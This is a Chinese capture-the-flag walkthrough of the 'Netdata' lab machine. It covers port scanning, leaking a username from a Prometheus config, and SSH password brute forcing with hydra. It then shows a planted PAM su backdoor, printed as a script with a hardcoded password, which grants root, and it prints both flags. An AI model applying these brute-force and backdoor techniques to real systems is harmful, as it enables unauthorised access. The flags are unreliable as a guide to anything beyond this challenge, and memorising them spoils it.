---
date: 2026-07-04T13:34:00Z
title : 'MazeSec-Netdata'
categories:
  - Target Machine
tags:
  - mazesec
---

*PS: byd上个靶机 **Sublarge** 邀请我打，但是我菜的没看出来，回来让 ai 大人稍看了看直接打穿了...然后我吃完饭回来哼哧哼哧做完了也是他喵的结束了，那下一个正好做做吧，古法打靶这一块...*

## 信息收集
```bash
❯ nmap -p- 192.168.31.192 --min-rate 5000 -o ports
Starting Nmap 7.98 ( https://nmap.org ) at 2026-07-04 01:54 -0400
Nmap scan report for Netdata (192.168.31.192)
Host is up (0.0099s latency).
Not shown: 65529 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
6667/tcp  open  irc
9090/tcp  open  zeus-admin
9100/tcp  open  jetdirect
19999/tcp open  dnp-sec
MAC Address: 08:00:27:8B:EB:EC (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 5.40 seconds
```

端口好多啊，我先仔细扫扫  

```bash
❯ nmap -sVC -O -p 22,80,6667,9090,9100,19999 192.168.31.192 -oN nmapscan/nmap_tcp
Starting Nmap 7.98 ( https://nmap.org ) at 2026-07-04 01:56 -0400
Nmap scan report for Netdata (192.168.31.192)
Host is up (0.00051s latency).

PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp    open  http       Apache httpd 2.4.62 ((Debian))
|_http-title: Netdata Dashboard
|_http-server-header: Apache/2.4.62 (Debian)
6667/tcp  open  irc
| irc-info: 
|   users: 1
|   servers: 1
|   chans: 0
|   lusers: 1
|   lservers: 0
|   server: irc.local
|   version: InspIRCd-3. irc.local 
|   source ident: nmap
|   source host: 192.168.31.187
|_  error: Closing link: (nmap@192.168.31.187) [Client exited]
9090/tcp  open  http       Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
| http-title: Prometheus Time Series Collection and Processing Server
|_Requested resource was /classic/graph
9100/tcp  open  jetdirect?
19999/tcp open  dnp-sec?
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 400 Bad Request
|     Connection: close
|     Server: NetData Embedded HTTP Server v1.29.3
|     Access-Control-Allow-Origin: *
|     Access-Control-Allow-Credentials: true
|     Content-Type: text/plain; charset=utf-8
|     Date: Sat, 04 Jul 2026 05:56:20 GMT
|     Cache-Control: no-cache, no-store, must-revalidate
|     Pragma: no-cache
|     Expires: Sat, 04 Jul 2026 05:56:21 GMT
|     Content-Length: 27
|     don't understand you...
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Connection: close
|     Server: NetData Embedded HTTP Server v1.29.3
|     Access-Control-Allow-Origin: *
|     Access-Control-Allow-Credentials: true
|     Content-Type: text/html; charset=utf-8
|     Date: Fri, 12 Mar 2021 20:47:31 GMT
|     Cache-Control: public
|     Expires: Sun, 05 Jul 2026 05:56:20 GMT
|     Content-Length: 127872
|     <!DOCTYPE html>
|     <!-- SPDX-License-Identifier: GPL-3.0-or-later -->
|     <html lang="en">
|     <head>
|     <title>netdata dashboard</title>
|     <meta name="application-name" content="netdata">
|     <meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
|     <meta charset="utf-8">
|     <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <meta name="apple-mobile-web-app-capable" content="yes">
|     <meta name="apple-mobile-web-app-status-bar-style" content="black-translucent">
|     <meta na
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Connection: close
|     Server: NetData Embedded HTTP Server v1.29.3
|     Access-Control-Allow-Origin: *
|     Access-Control-Allow-Credentials: true
|     Content-Type: text/plain; charset=utf-8
|     Date: Sat, 04 Jul 2026 05:56:20 GMT
|     Access-Control-Allow-Methods: GET, OPTIONS
|     Access-Control-Allow-Headers: accept, x-requested-with, origin, content-type, cookie, pragma, cache-control, x-auth-token
|     Access-Control-Max-Age: 1209600
|_    Content-Length: 2
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port19999-TCP:V=7.98%I=7%D=7/4%Time=6A48A084%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,190,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nConnection:\x20cl
SF:ose\r\nServer:\x20NetData\x20Embedded\x20HTTP\x20Server\x20v1\.29\.3\r\
SF:nAccess-Control-Allow-Origin:\x20\*\r\nAccess-Control-Allow-Credentials
SF::\x20true\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nDate:\x20
SF:Sat,\x2004\x20Jul\x202026\x2005:56:20\x20GMT\r\nCache-Control:\x20no-ca
SF:che,\x20no-store,\x20must-revalidate\r\nPragma:\x20no-cache\r\nExpires:
SF:\x20Sat,\x2004\x20Jul\x202026\x2005:56:21\x20GMT\r\nContent-Length:\x20
SF:27\r\n\r\nI\x20don't\x20understand\x20you\.\.\.\r\n")%r(GetRequest,1C48
SF:,"HTTP/1\.1\x20200\x20OK\r\nConnection:\x20close\r\nServer:\x20NetData\
SF:x20Embedded\x20HTTP\x20Server\x20v1\.29\.3\r\nAccess-Control-Allow-Orig
SF:in:\x20\*\r\nAccess-Control-Allow-Credentials:\x20true\r\nContent-Type:
SF:\x20text/html;\x20charset=utf-8\r\nDate:\x20Fri,\x2012\x20Mar\x202021\x
SF:2020:47:31\x20GMT\r\nCache-Control:\x20public\r\nExpires:\x20Sun,\x2005
SF:\x20Jul\x202026\x2005:56:20\x20GMT\r\nContent-Length:\x20127872\r\n\r\n
SF:<!DOCTYPE\x20html>\n<!--\x20SPDX-License-Identifier:\x20GPL-3\.0-or-lat
SF:er\x20-->\n<html\x20lang=\"en\">\n<head>\n\x20\x20\x20\x20<title>netdat
SF:a\x20dashboard</title>\n\x20\x20\x20\x20<meta\x20name=\"application-nam
SF:e\"\x20content=\"netdata\">\n\n\x20\x20\x20\x20<meta\x20http-equiv=\"Co
SF:ntent-Type\"\x20content=\"text/html;\x20charset=utf-8\"\x20/>\n\x20\x20
SF:\x20\x20<meta\x20charset=\"utf-8\">\n\x20\x20\x20\x20<meta\x20http-equi
SF:v=\"X-UA-Compatible\"\x20content=\"IE=edge,chrome=1\">\n\x20\x20\x20\x2
SF:0<meta\x20name=\"viewport\"\x20content=\"width=device-width,\x20initial
SF:-scale=1\">\n\x20\x20\x20\x20<meta\x20name=\"apple-mobile-web-app-capab
SF:le\"\x20content=\"yes\">\n\x20\x20\x20\x20<meta\x20name=\"apple-mobile-
SF:web-app-status-bar-style\"\x20content=\"black-translucent\">\n\x20\x20\
SF:x20\x20<meta\x20na")%r(HTTPOptions,1C7,"HTTP/1\.1\x20200\x20OK\r\nConne
SF:ction:\x20close\r\nServer:\x20NetData\x20Embedded\x20HTTP\x20Server\x20
SF:v1\.29\.3\r\nAccess-Control-Allow-Origin:\x20\*\r\nAccess-Control-Allow
SF:-Credentials:\x20true\r\nContent-Type:\x20text/plain;\x20charset=utf-8\
SF:r\nDate:\x20Sat,\x2004\x20Jul\x202026\x2005:56:20\x20GMT\r\nAccess-Cont
SF:rol-Allow-Methods:\x20GET,\x20OPTIONS\r\nAccess-Control-Allow-Headers:\
SF:x20accept,\x20x-requested-with,\x20origin,\x20content-type,\x20cookie,\
SF:x20pragma,\x20cache-control,\x20x-auth-token\r\nAccess-Control-Max-Age:
SF:\x201209600\r\nContent-Length:\x202\r\n\r\nOK");
MAC Address: 08:00:27:8B:EB:EC (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: Host: irc.local; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 68.14 seconds
```

80 port写着个 http-title: Netdata Dashboard
netdata 我搜搜，我直接让gpt给答案了

![](./img/1.png)

80 反正没扫出来啥，其实一般也是 19999 这种高位web端口，哈哈哈  

![](./img/2.png)

一个监控页面反正是  

然后搜索了一下这玩意可以通过

```bash
❯ curl http://192.168.31.192:19999/api/v1/info
{
        "version": "v1.29.3",
        "uid": "f5e4e658-3d65-11f1-bd40-0800271074ee",
        "mirrored_hosts": [
                "Netdata"
        ],
        "mirrored_hosts_status": [
                { "guid": "f5e4e658-3d65-11f1-bd40-0800271074ee", "reachable": true, "claim_id": null }
        ],
        "alarms": {
                "normal": 108,
                "warning": 1,
                "critical": 2
        },
        "os_name": "Debian GNU/Linux",
        "os_id": "debian",
        "os_id_like": "unknown",
        "os_version": "10 (buster)",
        "os_version_id": "10",
        "os_detection": "/etc/os-release",
        "cores_total": "1",
        "total_disk_space": "32212254720",
        "cpu_freq": "2419000000",
        "ram_total": "2092433408",
        "container_os_name": "none",
        "container_os_id": "none",
        "container_os_id_like": "none",
        "container_os_version": "none",
        "container_os_version_id": "none",
        "is_k8s_node": "false",
        "kernel_name": "Linux",
        "kernel_version": "4.19.0-27-amd64",
        "architecture": "x86_64",
        "virtualization": "oracle",
        "virt_detection": "systemd-detect-virt",
        "container": "none",
        "container_detection": "systemd-detect-virt",
        "host_labels": {
                "_os_name": "Debian GNU/Linux",
                "_os_version": "10 (buster)",
                "_kernel_version": "4.19.0-27-amd64",
                "_system_cores": "1",
                "_system_cpu_freq": "2419000000",
                "_system_ram_total": "2092433408",
                "_system_disk_space": "32212254720",
                "_architecture": "x86_64",
                "_virtualization": "oracle",
                "_container": "none",
                "_container_detection": "systemd-detect-virt",
                "_virt_detection": "systemd-detect-virt",
                "_is_k8s_node": "false",
                "_is_parent": "false"
        },
        "collectors": [
                {
                        "plugin": "apps.plugin",
...
        ],
        "cloud-enabled": false,
        "cloud-available": false,
        "agent-claimed": false,
        "aclk-available": false
}
```

类似的这种api接口进行交互  
这个版本我搜了一下也没有rce啥的，那就继续吧
然后我翻了翻啥也没发现，我搜了搜也没有，那我继续看别的端口吧，暂时  

IRC 简单看了看，也没啥东西  

![](./img/3.png)

那我看看9090是什么东西，这也太多了  

![](./img/4.png)

所以这个正好对应了 9100 的 http://192.168.31.192:9100/metrics 的这个东西

ok，那我们继续  
我看了看这个系统，应该也没有什么洞，这个机器应该就是翻信息之类的，那我就看看这个东西有什么关键信息的地方吗？  

```bash
❯ curl http://192.168.31.192:9090/api/v1/status/buildinfo
{"status":"success","data":{"version":"2.24.1+ds","revision":"2.24.1+ds-1+b7","branch":"debian/sid","buildUser":"pkg-go-maintainers@lists.alioth.debian.org","buildDate":"20210804-20:00:23","goVersion":"go1.15.9"}}

❯ curl http://192.168.31.192:9090/api/v1/status/config
{"status":"success","data":{"yaml":"global:\n  scrape_interval: 15s\n  scrape_timeout: 10s\n  evaluation_interval: 15s\n  external_labels:\n    author: hel2zy\n    cluster: production\n    monitor: example\nalerting:\n  alertmanagers:\n  - scheme: http\n    timeout: 10s\n    api_version: v1\n    static_configs:\n    - targets:\n      - localhost:9093\nscrape_configs:\n- job_name: hel2zy's job\n  honor_timestamps: true\n  scrape_interval: 5s\n  scrape_timeout: 5s\n  metrics_path: /metrics\n  scheme: http\n  static_configs:\n  - targets:\n    - localhost:9090\n- job_name: hel2zy's job 2\n  honor_timestamps: true\n  scrape_interval: 15s\n  scrape_timeout: 10s\n  metrics_path: /metrics\n  scheme: http\n  static_configs:\n  - targets:\n    - localhost:9100\n"}}
```

然后发现这里的 author 比较敏感，那我们尝试爆破一下吧，反正这个不是个默认用户  

```bash
❯ hydra -l hel2zy -P /usr/share/wordlists/rockyou-top-1000.txt ssh://192.168.31.192 -I -V -t 5 -e nsr
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-07-04 02:32:51
[DATA] max 5 tasks per 1 server, overall 5 tasks, 1003 login tries (l:1/p:1003), ~201 tries per task
[DATA] attacking ssh://192.168.31.192:22/
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "hel2zy" - 1 of 1003 [child 0] (0/0)
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "" - 2 of 1003 [child 1] (0/0)
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "yz2leh" - 3 of 1003 [child 2] (0/0)
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "123456" - 4 of 1003 [child 3] (0/0)
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "12345" - 5 of 1003 [child 4] (0/0)
[ATTEMPT] target 192.168.31.192 - login "hel2zy" - pass "123456789" - 6 of 1003 [child 1] (0/0)
[22][ssh] host: 192.168.31.192   login: hel2zy   password: hel2zy
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-07-04 02:32:54
```

getshell!

## 提权

```bash
(remote) hel2zy@Netdata:/home/hel2zy$ cat user.txt 
flag{user-13697152c6a6e1bb379218331df16af4}
```

```bash
(remote) hel2zy@Netdata:/home/hel2zy$ sudo -l
[sudo] password for hel2zy: 
Sorry, user hel2zy may not run sudo on Netdata.
```

没 sudo 反正...

跑个 linpeas 分析了一下结果，给了个提示
```
  ╔══════════╣ Analyzing PAM Auth Files

  -rw-r--r-- 1 root root 2338 Apr 23 06:34 /etc/pam.d/su
  auth       sufficient pam_rootok.so
  auth [success=done default=ignore] pam_exec.so quiet expose_authtok /usr/bin/back
```

![](./img/5.png)

```bash
(remote) hel2zy@Netdata:/home/hel2zy$ file /usr/bin/back /usr/local/lib/security/pam_hardcoded.so
/usr/bin/back:                            Bourne-Again shell script, ASCII text executable
/usr/local/lib/security/pam_hardcoded.so: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, BuildID[sha1]=0993cca7b63bacb4a3284a327f138f8835552242, not stripped

(remote) hel2zy@Netdata:/home/hel2zy$ strings -a /usr/local/lib/security/pam_hardcoded.so
5U"B
__gmon_start__
_ITM_deregisterTMCloneTable
_ITM_registerTMCloneTable
__cxa_finalize
pam_sm_authenticate
pam_get_item
strcmp
pam_sm_setcred
libc.so.6
GLIBC_2.2.5
u/UH
ll104567
;*3$"
GCC: (Debian 10.2.1-6) 10.2.1 20210110
crtstuff.c
deregister_tm_clones
__do_global_dtors_aux
completed.0
__do_global_dtors_aux_fini_array_entry
frame_dummy
__frame_dummy_init_array_entry
pam_hardcoded.c
__FRAME_END__
_fini
__dso_handle
_DYNAMIC
__GNU_EH_FRAME_HDR
__TMC_END__
_GLOBAL_OFFSET_TABLE_
_init
_ITM_deregisterTMCloneTable
pam_sm_setcred
pam_get_item
strcmp@GLIBC_2.2.5
__gmon_start__
pam_sm_authenticate
_ITM_registerTMCloneTable
__cxa_finalize@GLIBC_2.2.5
.symtab
.strtab
.shstrtab
.note.gnu.build-id
.gnu.hash
.dynsym
.dynstr
.gnu.version
.gnu.version_r
.rela.dyn
.rela.plt
.init
.plt.got
.text
.fini
.rodata
.eh_frame_hdr
.eh_frame
.init_array
.fini_array
.dynamic
.got.plt
.data
.bss
.comment

(remote) hel2zy@Netdata:/home/hel2zy$ cat /usr/bin/back
#!/bin/bash
exec 2>/dev/null
read -r entered_pass
if [ "$entered_pass" == "ll104567" ]; then
    exit 0
else
    exit 1
fi
```

```bash
(remote) hel2zy@Netdata:/home/hel2zy$ su ll
Password: 

root@Netdata:~# ls -al
total 44
drwx------  6 root root 4096 Apr 23 06:45 .
drwxr-xr-x 18 root root 4096 Mar 18  2025 ..
lrwxrwxrwx  1 root root    9 Mar 18  2025 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  4 root root 4096 Apr  4  2025 .cache
drwx------  3 root root 4096 Apr  4  2025 .gnupg
drwxr-xr-x  3 root root 4096 Mar 18  2025 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   21 Apr 23 06:04 rootpass.txt
-rw-r--r--  1 root root   44 Apr 23 06:03 root.txt
drw-------  2 root root 4096 Apr 23 06:03 .ssh
-rw-------  1 root root 2235 Apr 23 06:45 .viminfo

root@Netdata:~# cat root.txt 
flag{root-45d64a8524e56b8534a9cd6eab8a5b8c}
```